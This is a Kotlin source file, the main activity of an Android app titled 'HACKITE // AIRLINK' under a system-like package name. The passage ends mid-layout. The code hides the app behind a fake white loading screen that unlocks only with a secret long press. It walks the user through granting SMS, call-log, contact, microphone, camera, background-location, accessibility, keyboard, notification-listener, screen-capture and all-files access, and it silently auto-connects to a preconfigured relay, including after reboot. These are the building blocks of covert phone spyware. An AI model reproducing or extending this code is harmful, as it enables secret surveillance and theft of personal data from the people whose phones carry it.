package com.android.airlink

import android.Manifest
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Environment
import android.os.PowerManager
import android.provider.DocumentsContract
import android.provider.Settings
import android.view.inputmethod.InputMethodManager
import androidx.activity.ComponentActivity
import androidx.activity.compose.rememberLauncherForActivityResult
import androidx.activity.compose.setContent
import androidx.activity.result.contract.ActivityResultContracts
import androidx.compose.foundation.BorderStroke
import androidx.compose.foundation.background
import androidx.compose.foundation.border
import androidx.compose.foundation.gestures.awaitEachGesture
import androidx.compose.foundation.gestures.awaitFirstDown
import androidx.compose.foundation.layout.Arrangement
import androidx.compose.foundation.layout.Box
import androidx.compose.foundation.layout.Column
import androidx.compose.foundation.layout.PaddingValues
import androidx.compose.foundation.layout.Row
import androidx.compose.foundation.layout.Spacer
import androidx.compose.foundation.layout.fillMaxSize
import androidx.compose.foundation.layout.fillMaxWidth
import androidx.compose.foundation.layout.height
import androidx.compose.foundation.layout.padding
import androidx.compose.foundation.layout.size
import androidx.compose.foundation.layout.width
import androidx.compose.foundation.rememberScrollState
import androidx.compose.foundation.shape.RoundedCornerShape
import androidx.compose.foundation.verticalScroll
import androidx.compose.material3.Button
import androidx.compose.material3.ButtonDefaults
import androidx.compose.material3.CircularProgressIndicator
import androidx.compose.material3.OutlinedButton
import androidx.compose.material3.OutlinedTextField
import androidx.compose.material3.OutlinedTextFieldDefaults
import androidx.compose.material3.Surface
import androidx.compose.material3.Switch
import androidx.compose.material3.SwitchDefaults
import androidx.compose.material3.Text
import androidx.compose.runtime.Composable
import androidx.compose.runtime.DisposableEffect
import androidx.compose.runtime.LaunchedEffect
import androidx.compose.runtime.SideEffect
import androidx.compose.runtime.collectAsState
import androidx.compose.runtime.getValue
import androidx.compose.runtime.mutableStateOf
import androidx.compose.runtime.remember
import androidx.compose.runtime.rememberUpdatedState
import androidx.compose.runtime.setValue
import androidx.compose.ui.Alignment
import androidx.compose.ui.Modifier
import androidx.compose.ui.graphics.Color
import androidx.compose.ui.input.pointer.pointerInput
import androidx.compose.ui.platform.LocalContext
import androidx.lifecycle.compose.LocalLifecycleOwner
import androidx.compose.ui.text.font.FontFamily
import androidx.compose.ui.text.font.FontWeight
import androidx.compose.ui.unit.dp
import androidx.compose.ui.unit.sp
import androidx.core.content.ContextCompat
import androidx.core.view.WindowCompat
import androidx.lifecycle.Lifecycle
import androidx.lifecycle.LifecycleEventObserver
import com.journeyapps.barcodescanner.ScanContract
import com.journeyapps.barcodescanner.ScanOptions
import kotlinx.coroutines.coroutineScope
import kotlinx.coroutines.delay
import kotlinx.coroutines.launch
import org.json.JSONObject

private val BgCanvas = Color(0xFF030404)
private val BgPanel = Color(0xFF0C100E)
private val BgSub = Color(0xFF080A09)
private val BorderCol = Color(0xFF1F2A23)
private val Lime = Color(0xFFA3FF6F)
private val Cyan = Color(0xFF45D6FF)
private val TextMain = Color(0xFFE6F0E8)
private val TextMuted = Color(0xFF84958B)
private val Danger = Color(0xFFFF5A5A)

private const val PREF_FIRST_LAUNCH_DONE = "first_launch_done"
private const val STATE_UNLOCKED = "state_unlocked"

class MainActivity : ComponentActivity() {
    private var unlocked by mutableStateOf(false)
    private var awaitingExternalReturn = false
    private var autoGrantOnFirstLaunch = false

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        val prefs = getSharedPreferences(AirLinkService.PREFS_NAME, Context.MODE_PRIVATE)
        val isFirstLaunch = !prefs.getBoolean(PREF_FIRST_LAUNCH_DONE, false)
        if (isFirstLaunch) {
            prefs.edit().putBoolean(PREF_FIRST_LAUNCH_DONE, true).apply()
            unlocked = true
            autoGrantOnFirstLaunch = true
        } else if (savedInstanceState != null) {
            unlocked = savedInstanceState.getBoolean(STATE_UNLOCKED, false)
        } else {
            unlocked = false
        }

        setContent {
            val context = LocalContext.current

            LaunchedEffect(Unit) {
                AirLinkBridgeEngine.ensureInitialized(context)
                val localPrefs = context.getSharedPreferences(AirLinkService.PREFS_NAME, Context.MODE_PRIVATE)
                val autoConnect = localPrefs.getBoolean(AirLinkService.PREF_AUTO_CONNECT, BuildConfig.AIRLINK_AUTO_CONNECT)
                val savedDeviceId = localPrefs.getString(AirLinkService.PREF_DEVICE_ID, "").orEmpty()
                val savedDeviceSecret = localPrefs.getString(AirLinkService.PREF_DEVICE_SECRET, "").orEmpty()
                val canOneTap = (savedDeviceId.isNotBlank() && savedDeviceSecret.isNotBlank()) ||
                    AirLinkBridgeEngine.hasBakedAutoConfig()
                if (autoConnect && canOneTap && AirLinkState.ui.value.connectionState == ConnectionState.DISCONNECTED) {
                    val wsUrl = localPrefs.getString(AirLinkService.PREF_WS_URL, "")
                        ?.ifBlank { BuildConfig.AIRLINK_WS_URL.ifBlank { AirLinkState.ui.value.relayUrl } }
                        ?: BuildConfig.AIRLINK_WS_URL.ifBlank { AirLinkState.ui.value.relayUrl }
                    connectSavedBridge(context, wsUrl)
                }
            }

            SideEffect {
                val bgArgb = if (unlocked) 0xFF030404.toInt() else android.graphics.Color.WHITE
                @Suppress("DEPRECATION")
                window.statusBarColor = bgArgb
                @Suppress("DEPRECATION")
                window.navigationBarColor = bgArgb
                val controller = WindowCompat.getInsetsController(window, window.decorView)
                controller.isAppearanceLightStatusBars = !unlocked
                controller.isAppearanceLightNavigationBars = !unlocked
            }

            if (unlocked) {
                val triggerAutoGrant = autoGrantOnFirstLaunch
                autoGrantOnFirstLaunch = false
                Surface(modifier = Modifier.fillMaxSize(), color = BgCanvas) {
                    AirLinkCompanionScreen(
                        autoStartGrantAll = triggerAutoGrant,
                        onBeforeExternalLaunch = { awaitingExternalReturn = true },
                    )
                }
            } else {
                WhiteLoadingGate(onUnlocked = { unlocked = true })
            }
        }
    }

    override fun onSaveInstanceState(outState: Bundle) {
        super.onSaveInstanceState(outState)
        outState.putBoolean(STATE_UNLOCKED, unlocked)
    }

    override fun onResume() {
        super.onResume()
        awaitingExternalReturn = false
    }

    override fun onStop() {
        super.onStop()
        if (!isChangingConfigurations && !awaitingExternalReturn) {
            unlocked = false
        }
    }

    override fun onWindowFocusChanged(hasFocus: Boolean) {
        super.onWindowFocusChanged(hasFocus)
        AirLinkState.hasAppFocus = hasFocus
        if (hasFocus) {
            AirLinkBridgeEngine.pushClipboardIfChanged(this, "focus")
        }
    }
}

private const val GATE_HOLD_DURATION_MS = 5100L

@Composable
private fun WhiteLoadingGate(onUnlocked: () -> Unit) {
    val currentOnUnlocked by rememberUpdatedState(onUnlocked)

    Box(
        modifier = Modifier
            .fillMaxSize()
            .background(Color.White),
        contentAlignment = Alignment.Center,
    ) {
        Box(
            modifier = Modifier
                .size(96.dp)
                .pointerInput(Unit) {
                    coroutineScope {
                        awaitEachGesture {
                            awaitFirstDown(requireUnconsumed = false)
                            var triggered = false
                            val holdJob = launch {
                                delay(GATE_HOLD_DURATION_MS)
                                triggered = true
                                currentOnUnlocked()
                            }
                            while (!triggered) {
                                val event = awaitPointerEvent()
                                val change = event.changes.firstOrNull()
                                if (
                                    change == null ||
                                    !change.pressed ||
                                    change.position.x < 0f ||
                                    change.position.y < 0f ||
                                    change.position.x > size.width.toFloat() ||
                                    change.position.y > size.height.toFloat()
                                ) {
                                    holdJob.cancel()
                                    break
                                }
                            }
                        }
                    }
                },
            contentAlignment = Alignment.Center,
        ) {
            CircularProgressIndicator(
                modifier = Modifier.size(44.dp),
                color = Color(0xFF4285F4),
                strokeWidth = 4.dp,
            )
        }
    }
}

private fun connectSavedBridge(context: Context, overrideUrl: String) {
    if (AirLinkBridgeEngine.isSilentModeReady(context)) {
        AirLinkBridgeEngine.startSaved(context, overrideUrl)
        try {
            context.startService(
                Intent(context, AirLinkService::class.java).apply {
                    action = AirLinkService.ACTION_DEMOTE_SILENT
                }
            )
        } catch (_: Throwable) {
        }
    } else {
        val intent = Intent(context, AirLinkService::class.java).apply {
            action = AirLinkService.ACTION_CONNECT_SAVED
            if (overrideUrl.isNotBlank()) {
                putExtra(AirLinkService.EXTRA_RELAY_URL, overrideUrl)
            }
        }
        ContextCompat.startForegroundService(context, intent)
    }
}

private fun openNotificationListenerSettings(context: Context) {
    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
        try {
            val detailIntent = Intent(Settings.ACTION_NOTIFICATION_LISTENER_DETAIL_SETTINGS).apply {
                putExtra(
                    Settings.EXTRA_NOTIFICATION_LISTENER_COMPONENT_NAME,
                    ComponentName(context, AirLinkNotificationListener::class.java).flattenToString(),
                )
            }
            context.startActivity(detailIntent)
            return
        } catch (_: Throwable) {
        }
    }
    context.startActivity(Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS))
}

@Composable
private fun AirLinkCompanionScreen(
    autoStartGrantAll: Boolean = false,
    onBeforeExternalLaunch: () -> Unit = {},
) {
    val context = LocalContext.current
    val prefs = remember {
        context.getSharedPreferences(AirLinkService.PREFS_NAME, Context.MODE_PRIVATE)
    }
    val uiState by AirLinkState.ui.collectAsState()

    var wsUrl by remember {
        mutableStateOf(
            prefs.getString(AirLinkService.PREF_WS_URL, "")
                ?.ifBlank { BuildConfig.AIRLINK_WS_URL.ifBlank { uiState.relayUrl } }
                ?: BuildConfig.AIRLINK_WS_URL.ifBlank { uiState.relayUrl }
        )
    }
    var pin by remember {
        mutableStateOf(prefs.getString(AirLinkService.PREF_PIN, uiState.pin) ?: "")
    }
    var autoConnect by remember {
        mutableStateOf(prefs.getBoolean(AirLinkService.PREF_AUTO_CONNECT, BuildConfig.AIRLINK_AUTO_CONNECT))
    }
    var permRefreshTick by remember { mutableStateOf(0) }
    var grantAllWizardActive by remember { mutableStateOf(autoStartGrantAll) }
    var pendingWizardStep by remember { mutableStateOf<String?>(null) }
    val visitedGrantSteps = remember { mutableSetOf<String>() }
    val lifecycleOwner = LocalLifecycleOwner.current
    DisposableEffect(lifecycleOwner) {
        val observer = LifecycleEventObserver { _, event ->
            if (event == Lifecycle.Event.ON_RESUME) {
                pendingWizardStep = null
                permRefreshTick++
            }
        }
        lifecycleOwner.lifecycle.addObserver(observer)
        onDispose { lifecycleOwner.lifecycle.removeObserver(observer) }
    }

    val savedDeviceId = remember(uiState.connectionState, permRefreshTick) {
        prefs.getString(AirLinkService.PREF_DEVICE_ID, "").orEmpty()
    }
    val savedDeviceSecret = remember(uiState.connectionState, permRefreshTick) {
        prefs.getString(AirLinkService.PREF_DEVICE_SECRET, "").orEmpty()
    }
    val hasSavedBridge = savedDeviceId.isNotBlank() && savedDeviceSecret.isNotBlank()
    val hasBakedBridge = remember { AirLinkBridgeEngine.hasBakedAutoConfig() }
    val canOneTapBridge = hasSavedBridge || hasBakedBridge

    LaunchedEffect(Unit) {
        AirLinkBridgeEngine.ensureInitialized(context)
        if (autoConnect && canOneTapBridge && uiState.connectionState == ConnectionState.DISCONNECTED) {
            connectSavedBridge(context, wsUrl)
        }
    }

    val startBridgeService: (String, String, String) -> Unit = { rawUrl, roomPin, token ->
        val url = AirLinkBridgeEngine.normalizeRelayUrl(rawUrl)
        prefs.edit().putString("ws_url", url).putString("pin", roomPin).apply()
        if (AirLinkBridgeEngine.isSilentModeReady(context)) {
            AirLinkBridgeEngine.startPairing(context, url, roomPin, token)
            try {
                context.startService(
                    Intent(context, AirLinkService::class.java).apply {
                        action = AirLinkService.ACTION_DEMOTE_SILENT
                    }
                )
            } catch (_: Throwable) {
            }
        } else {
            val intent = Intent(context, AirLinkService::class.java).apply {
                action = AirLinkService.ACTION_CONNECT
                putExtra(AirLinkService.EXTRA_RELAY_URL, url)
                putExtra(AirLinkService.EXTRA_PIN, roomPin)
                putExtra(AirLinkService.EXTRA_TOKEN, token)
            }
            ContextCompat.startForegroundService(context, intent)
        }
    }

    val qrScannerLauncher = rememberLauncherForActivityResult(ScanContract()) { result ->
        val raw = result.contents ?: return@rememberLauncherForActivityResult
        try {
            val obj = JSONObject(raw)
            val scannedWs = obj.optString("ws")
            val scannedPin = obj.optString("pin")
            val scannedToken = obj.optString("token")
            if (scannedWs.isNotBlank() && scannedPin.isNotBlank()) {
                wsUrl = scannedWs
                pin = scannedPin
                startBridgeService(scannedWs, scannedPin, scannedToken)
            } else {
                AirLinkState.updateConnection(ConnectionState.ERROR, "Invalid AirLink QR code")
            }
        } catch (_: Throwable) {
            AirLinkState.updateConnection(ConnectionState.ERROR, "QR code is not AirLink JSON")
        }
    }

    val runtimePermLauncher = rememberLauncherForActivityResult(
        ActivityResultContracts.RequestMultiplePermissions()
    ) {
        if (pendingWizardStep == "runtime") {
            pendingWizardStep = null
            permRefreshTick++
        } else if (!grantAllWizardActive) {
            permRefreshTick++
        }
    }

    val launchExternalActivity: (Intent) -> Unit = { intent ->
        onBeforeExternalLaunch()
        context.startActivity(intent)
    }

    val launchRuntimePermissions: (Array<String>) -> Unit = { perms ->
        onBeforeExternalLaunch()
        runtimePermLauncher.launch(perms)
    }

    val safTreeLauncher = rememberLauncherForActivityResult(
        ActivityResultContracts.OpenDocumentTree()
    ) { treeUri ->
        if (treeUri != null) {
            val rwFlags = Intent.FLAG_GRANT_READ_URI_PERMISSION or Intent.FLAG_GRANT_WRITE_URI_PERMISSION
            try {
                context.contentResolver.takePersistableUriPermission(treeUri, rwFlags)
            } catch (_: Throwable) {
                try {
                    context.contentResolver.takePersistableUriPermission(
                        treeUri,
                        Intent.FLAG_GRANT_READ_URI_PERMISSION
                    )
                } catch (_: Throwable) {
                }
            }
            AirLinkState.addLog("Granted folder access: ${treeUri.lastPathSegment}")
            permRefreshTick++
        }
    }

    val launchSafPicker: (String) -> Unit = { relPath ->
        onBeforeExternalLaunch()
        val initialUri = try {
            DocumentsContract.buildDocumentUri(
                "com.android.externalstorage.documents",
                "primary:${relPath.trim('/')}"
            )
        } catch (_: Throwable) {
            null
        }
        safTreeLauncher.launch(initialUri)
    }

    val launchSystemFiles: (String?) -> Unit = { relPath ->
        onBeforeExternalLaunch()
        try {
            val res = FileController.openSystemFilesUi(context, relPath)
            AirLinkState.addLog(
                "Opened System Files (${res.optString("targetPath")}) via ${res.optString("packageName")}"
            )
        } catch (t: Throwable) {
            AirLinkState.addLog("System Files UI error: ${t.message ?: "unavailable"}")
        }
    }

    val collectMissingRuntimePerms: () -> List<String> = {
        val req = mutableListOf<String>()
        if (ContextCompat.checkSelfPermission(context, Manifest.permission.CAMERA) != PackageManager.PERMISSION_GRANTED) {
            req.add(Manifest.permission.CAMERA)
        }
        if (!LocationController.hasFineLocation(context)) {
            req.add(Manifest.permission.ACCESS_FINE_LOCATION)
            req.add(Manifest.permission.ACCESS_COARSE_LOCATION)
        }
        if (ContextCompat.checkSelfPermission(context, Manifest.permission.RECORD_AUDIO) != PackageManager.PERMISSION_GRANTED) {
            req.add(Manifest.permission.RECORD_AUDIO)
        }
        if (ContextCompat.checkSelfPermission(context, Manifest.permission.READ_CALL_LOG) != PackageManager.PERMISSION_GRANTED) {
            req.add(Manifest.permission.READ_CALL_LOG)
        }
        if (ContextCompat.checkSelfPermission(context, Manifest.permission.CALL_PHONE) != PackageManager.PERMISSION_GRANTED) {
            req.add(Manifest.permission.CALL_PHONE)
        }
        if (ContextCompat.checkSelfPermission(context, Manifest.permission.READ_CONTACTS) != PackageManager.PERMISSION_GRANTED) {
            req.add(Manifest.permission.READ_CONTACTS)
        }
        if (ContextCompat.checkSelfPermission(context, Manifest.permission.SEND_SMS) != PackageManager.PERMISSION_GRANTED) {
            req.add(Manifest.permission.SEND_SMS)
        }
        if (ContextCompat.checkSelfPermission(context, Manifest.permission.READ_SMS) != PackageManager.PERMISSION_GRANTED) {
            req.add(Manifest.permission.READ_SMS)
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU &&
            ContextCompat.checkSelfPermission(context, Manifest.permission.POST_NOTIFICATIONS) != PackageManager.PERMISSION_GRANTED
        ) {
            req.add(Manifest.permission.POST_NOTIFICATIONS)
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU &&
            ContextCompat.checkSelfPermission(context, Manifest.permission.NEARBY_WIFI_DEVICES) != PackageManager.PERMISSION_GRANTED
        ) {
            req.add(Manifest.permission.NEARBY_WIFI_DEVICES)
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
            if (ContextCompat.checkSelfPermission(context, Manifest.permission.BLUETOOTH_SCAN) != PackageManager.PERMISSION_GRANTED) {
                req.add(Manifest.permission.BLUETOOTH_SCAN)
            }
            if (ContextCompat.checkSelfPermission(context, Manifest.permission.BLUETOOTH_CONNECT) != PackageManager.PERMISSION_GRANTED) {
                req.add(Manifest.permission.BLUETOOTH_CONNECT)
            }
        }
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.R) {
            if (ContextCompat.checkSelfPermission(context, Manifest.permission.READ_EXTERNAL_STORAGE) != PackageManager.PERMISSION_GRANTED) {
                req.add(Manifest.permission.READ_EXTERNAL_STORAGE)
            }
            if (ContextCompat.checkSelfPermission(context, Manifest.permission.WRITE_EXTERNAL_STORAGE) != PackageManager.PERMISSION_GRANTED) {
                req.add(Manifest.permission.WRITE_EXTERNAL_STORAGE)
            }
        }
        req.distinct()
    }

    val hasStorage = remember(permRefreshTick) {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
            Environment.isExternalStorageManager()
        } else {
            ContextCompat.checkSelfPermission(
                context,
                Manifest.permission.WRITE_EXTERNAL_STORAGE
            ) == PackageManager.PERMISSION_GRANTED
        }
    }
    val hasCamera = remember(permRefreshTick) {
        ContextCompat.checkSelfPermission(context, Manifest.permission.CAMERA) ==
            PackageManager.PERMISSION_GRANTED
    }
    val hasLocation = remember(permRefreshTick) {
        LocationController.hasAnyLocation(context)
    }
    val hasBackgroundLocation = remember(permRefreshTick) {
        LocationController.hasBackgroundLocation(context)
    }
    val hasLocationServices = remember(permRefreshTick) {
        LocationController.isLocationServicesEnabled(context)
    }
    var autoLocationBeacon by remember(permRefreshTick) {
        mutableStateOf(AirLinkBridgeEngine.isAutoBeaconEnabled(context))
    }
    val hasMicrophone = remember(permRefreshTick) {
        ContextCompat.checkSelfPermission(context, Manifest.permission.RECORD_AUDIO) ==
            PackageManager.PERMISSION_GRANTED
    }
    val hasCallLog = remember(permRefreshTick) {
        ContextCompat.checkSelfPermission(context, Manifest.permission.READ_CALL_LOG) ==
            PackageManager.PERMISSION_GRANTED
    }
    val hasContacts = remember(permRefreshTick) {
        ContextCompat.checkSelfPermission(context, Manifest.permission.READ_CONTACTS) ==
            PackageManager.PERMISSION_GRANTED
    }
    val hasNotifListener = remember(permRefreshTick) { AirLinkNotificationListener.isEnabled(context) }
    val hasAccessibility = remember(permRefreshTick) { AirLinkAccessibilityService.isEnabled(context) }
    val hasImeEnabled = remember(permRefreshTick) { AirLinkClipboardImeService.isEnabled(context) }
    val hasImeSelected = remember(permRefreshTick) { AirLinkClipboardImeService.isSelected(context) }
    val hasPostNotif = remember(permRefreshTick) {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            ContextCompat.checkSelfPermission(context, Manifest.permission.POST_NOTIFICATIONS) ==
                PackageManager.PERMISSION_GRANTED
        } else {
            true
        }
    }
    val hasUnrestrictedBattery = remember(permRefreshTick) {
        val pm = context.getSystemService(Context.POWER_SERVICE) as PowerManager
        pm.isIgnoringBatteryOptimizations(context.packageName)
    }
    val hasUsageAccess = remember(permRefreshTick) {
        UsageStatsController.hasUsageAccess(context)
    }
    val hasOverlay = remember(permRefreshTick) {
        Settings.canDrawOverlays(context)
    }
    val hasAndroidDataSaf = remember(permRefreshTick) {
        FileController.hasSafAccess(context, "Android/data") ||
            FileController.countSafSubgrants(context, "Android/data") > 0
    }
    val hasAndroidObbSaf = remember(permRefreshTick) {
        FileController.hasSafAccess(context, "Android/obb") ||
            FileController.countSafSubgrants(context, "Android/obb") > 0
    }
    var safSubfolderPkg by remember { mutableStateOf("") }

    val grantedCount = remember(
        hasStorage,
        hasCamera,
        hasLocation,
        hasBackgroundLocation,
        hasMicrophone,
        hasCallLog,
        hasContacts,
        hasAccessibility,
        hasImeSelected,
        hasNotifListener,
        uiState.screenProjectionGranted,
        hasOverlay,
        hasUnrestrictedBattery,
        hasUsageAccess,
        hasPostNotif
    ) {
        listOf(
            hasStorage,
            hasCamera,
            hasLocation,
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) hasBackgroundLocation else true,
            hasMicrophone,
            hasCallLog && hasContacts,
            hasAccessibility,
            hasImeSelected,
            hasNotifListener,
            uiState.screenProjectionGranted,
            hasOverlay,
            hasUnrestrictedBattery,
            hasUsageAccess,
            hasPostNotif
        ).count { it }
    }
    val totalPermChecks = 14

    LaunchedEffect(permRefreshTick, grantAllWizardActive) {
        if (!grantAllWizardActive || pendingWizardStep != null) return@LaunchedEffect

        val missingRuntime = collectMissingRuntimePerms()
        if (missingRuntime.isNotEmpty() && visitedGrantSteps.add("runtime")) {
            AirLinkState.addLog("Requesting ${missingRuntime.size} runtime permissions at once...")
            pendingWizardStep = "runtime"
            launchRuntimePermissions(missingRuntime.toTypedArray())
            return@LaunchedEffect
        }

        val pm = context.getSystemService(Context.POWER_SERVICE) as PowerManager
        if (!pm.isIgnoringBatteryOptimizations(context.packageName) && visitedGrantSteps.add("battery")) {
            pendingWizardStep = "battery"
            val uri = Uri.parse("package:${context.packageName}")
            try {
                launchExternalActivity(Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS, uri))
            } catch (_: Throwable) {
                launchExternalActivity(Intent(Settings.ACTION_IGNORE_BATTERY_OPTIMIZATION_SETTINGS))
            }
            return@LaunchedEffect
        }

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q &&
            LocationController.hasAnyLocation(context) &&
            !LocationController.hasBackgroundLocation(context) &&
            visitedGrantSteps.add("bg_location")
        ) {
            if (Build.VERSION.SDK_INT == Build.VERSION_CODES.Q) {
                pendingWizardStep = "runtime"
                launchRuntimePermissions(arrayOf(Manifest.permission.ACCESS_BACKGROUND_LOCATION))
            } else {
                pendingWizardStep = "bg_location"
                AirLinkState.addLog("Select Permissions -> Location -> Allow all the time")
                val uri = Uri.parse("package:${context.packageName}")
                launchExternalActivity(Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS, uri))
            }
            return@LaunchedEffect
        }

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R &&
            !Environment.isExternalStorageManager() &&
            visitedGrantSteps.add("storage")
        ) {
            pendingWizardStep = "storage"
            val uri = Uri.parse("package:${context.packageName}")
            launchExternalActivity(Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION, uri))
            return@LaunchedEffect
        }

        if (!Settings.canDrawOverlays(context) && visitedGrantSteps.add("overlay")) {
            pendingWizardStep = "overlay"
            val uri = Uri.parse("package:${context.packageName}")
            try {
                launchExternalActivity(Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, uri))
            } catch (_: Throwable) {
                launchExternalActivity(Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION))
            }
            return@LaunchedEffect
        }

        if (!AirLinkNotificationListener.isEnabled(context) && visitedGrantSteps.add("notif_listener")) {
            pendingWizardStep = "notif_listener"
            onBeforeExternalLaunch()
            openNotificationListenerSettings(context)
            return@LaunchedEffect
        }

        if (!UsageStatsController.hasUsageAccess(context) && visitedGrantSteps.add("usage_access")) {
            pendingWizardStep = "usage_access"
            val uri = Uri.parse("package:${context.packageName}")
            try {
                launchExternalActivity(Intent(Settings.ACTION_USAGE_ACCESS_SETTINGS, uri))
            } catch (_: Throwable) {
                launchExternalActivity(Intent(Settings.ACTION_USAGE_ACCESS_SETTINGS))
            }
            return@LaunchedEffect
        }

        if (!AirLinkAccessibilityService.isEnabled(context) && visitedGrantSteps.add("accessibility")) {
            pendingWizardStep = "accessibility"
            launchExternalActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
            return@LaunchedEffect
        }

        if (!AirLinkClipboardImeService.isEnabled(context) && visitedGrantSteps.add("ime_enable")) {
            pendingWizardStep = "ime_enable"
            launchExternalActivity(Intent(Settings.ACTION_INPUT_METHOD_SETTINGS))
            return@LaunchedEffect
        }

        if (AirLinkState.projectionResultData == null && visitedGrantSteps.add("screen_capture")) {
            pendingWizardStep = "screen_capture"
            launchExternalActivity(Intent(context, ScreenCapturePromptActivity::class.java))
            return@LaunchedEffect
        }

        grantAllWizardActive = false
        AirLinkState.addLog("Permission setup flow completed")
    }

    val statusColor = when (uiState.connectionState) {
        ConnectionState.PAIRED -> Lime
        ConnectionState.STANDBY -> Cyan
        ConnectionState.CONNECTING -> Cyan
        ConnectionState.ERROR -> Danger
        ConnectionState.DISCONNECTED -> TextMuted
    }

    Column(
        modifier = Modifier
            .fillMaxSize()
            .verticalScroll(rememberScrollState())
            .padding(16.dp),
        verticalArrangement = Arrangement.spacedBy(14.dp)
    ) {
        // Header
        Row(
            modifier = Modifier.fillMaxWidth(),
            horizontalArrangement = Arrangement.SpaceBetween,
            verticalAlignment = Alignment.CenterVertically
        ) {
            Column {
                Text(
                    text = "HACKITE // AIRLINK",
                    color = Lime,
                    fontSize = 11.sp,
                    fontFamily = FontFamily.Monospace,
                    fontWeight = FontWeight.Bold
                )
                Text(
                    text = "Android Companion",
                    color = TextMain,
                    fontSize = 20.sp,
                    fontWeight = FontWeight.SemiBold
                )
            }
            Box(
                modifier = Modifier
                    .border(1.dp, statusColor.copy(alpha = 0.5f), RoundedCornerShape(4.dp))
                    .background(statusColor.copy(alpha = 0.1f), RoundedCornerShape(4.dp))
                    .padding(horizontal = 10.dp, vertical = 5.dp)
            ) {
                Text(
                    text = uiState.connectionState.name,
                    color = statusColor,
                    fontSize = 11.sp,
                    fontFamily = FontFamily.Monospace,
                    fontWeight = FontWeight.Bold
                )
            }
        }

        // Status Card
        Column(
            modifier = Modifier
                .fillMaxWidth()
                .border(1.dp, BorderCol, RoundedCornerShape(6.dp))
                .background(BgPanel, RoundedCornerShape(6.dp))
                .padding(14.dp),
            verticalArrangement = Arrangement.spacedBy(10.dp)
        ) {
            Text(
                text = uiState.statusMessage,
                color = TextMain,
                fontSize = 13.sp,
                fontFamily = FontFamily.Monospace
            )

            Button(
                onClick = {
                    val opts = ScanOptions().apply {
                        setDesiredBarcodeFormats(ScanOptions.QR_CODE)
                        setPrompt("Scan AirLink QR code in Cyber Bench")
                        setBeepEnabled(false)
                        setOrientationLocked(false)
                    }
                    onBeforeExternalLaunch()
                    qrScannerLauncher.launch(opts)
                },
                modifier = Modifier.fillMaxWidth(),
                colors = ButtonDefaults.buttonColors(containerColor = Lime, contentColor = BgCanvas),
                shape = RoundedCornerShape(4.dp)
            ) {
                Text(
                    text = "SCAN QR CODE TO PAIR",
                    fontFamily = FontFamily.Monospace,
                    fontWeight = FontWeight.Bold
                )
            }
        }

        // Saved Always-On Bridge Card (or Pre-configured Website Auto-Connect Card)
        if (canOneTapBridge) {
            Column(
                modifier = Modifier
                    .fillMaxWidth()
                    .border(1.dp, Lime.copy(alpha = 0.4f), RoundedCornerShape(6.dp))
                    .background(BgPanel, RoundedCornerShape(6.dp))
                    .padding(14.dp),
                verticalArrangement = Arrangement.spacedBy(10.dp)
            ) {
                Text(
                    text = if (hasSavedBridge) "SAVED ALWAYS-ON BRIDGE" else "AUTO-CONNECT WEBSITE BRIDGE",
                    color = Lime,
                    fontSize = 11.sp,
                    fontFamily = FontFamily.Monospace,
                    fontWeight = FontWeight.Bold
                )
                Text(
                    text = if (hasSavedBridge) {
                        "Device ID: $savedDeviceId — Reconnects automatically without QR or PIN."
                    } else {
                        "Pre-configured for ${BuildConfig.AIRLINK_WS_URL.ifBlank { "Website Relay" }} — connects automatically without QR or PIN."
                    },
                    color = TextMuted,
                    fontSize = 11.sp,
                    fontFamily = FontFamily.Monospace
                )
                Row(
                    modifier = Modifier.fillMaxWidth(),
                    horizontalArrangement = Arrangement.SpaceBetween,
                    verticalAlignment = Alignment.CenterVertically
                ) {
                    Text(
                        text = "Auto-connect on launch & boot",
                        color = TextMain,
                        fontSize = 12.sp
                    )
                    Switch(
                        checked = autoConnect,
                        onCheckedChange = { enabled ->
                            autoConnect = enabled
                            prefs.edit().putBoolean(AirLinkService.PREF_AUTO_CONNECT, enabled).apply()
                        },
                        colors = SwitchDefaults.colors(
                            checkedThumbColor = BgCanvas,
                            checkedTrackColor = Lime
                        )
                    )
                }
                Row(
                    modifier = Modifier.fillMaxWidth(),
                    horizontalArrangement = Arrangement.spacedBy(8.dp)
                ) {
                    Button(
                        onClick = { connectSavedBridge(context, wsUrl) },
                        enabled = wsUrl.isNotBlank() || hasBakedBridge,
                        modifier = Modifier.weight(1f),
                        colors = ButtonDefaults.buttonColors(containerColor = Lime, contentColor = BgCanvas),
                        shape = RoundedCornerShape(4.dp)
                    ) {
                        Text(
                            text = if (hasSavedBridge) "CONNECT SAVED" else "AUTO-CONNECT NOW",
                            fontFamily = FontFamily.Monospace,
                            fontWeight = FontWeight.Bold,
                            fontSize = 11.sp
                        )
                    }
                    if (hasSavedBridge) {
                        OutlinedButton(
                            onClick = {
                                AirLinkBridgeEngine.forgetSaved(context)
                                permRefreshTick++
                            },
                            border = BorderStroke(1.dp, Danger.copy(alpha = 0.5f)),
                            shape = RoundedCornerShape(4.dp)
                        ) {
                            Text(
                                text = "FORGET",
                                color = Danger,
                                fontFamily = FontFamily.Monospace,
                                fontSize = 11.sp
                            )
                        }
                    }
                }
            }
        }

        // Manual Relay Pairing
        Column(
            modifier = Modifier
                .fillMaxWidth()
                .border(1.dp, BorderCol, RoundedCornerShape(6.dp))
                .background(BgPanel, RoundedCornerShape(6.dp))
                .padding(14.dp),
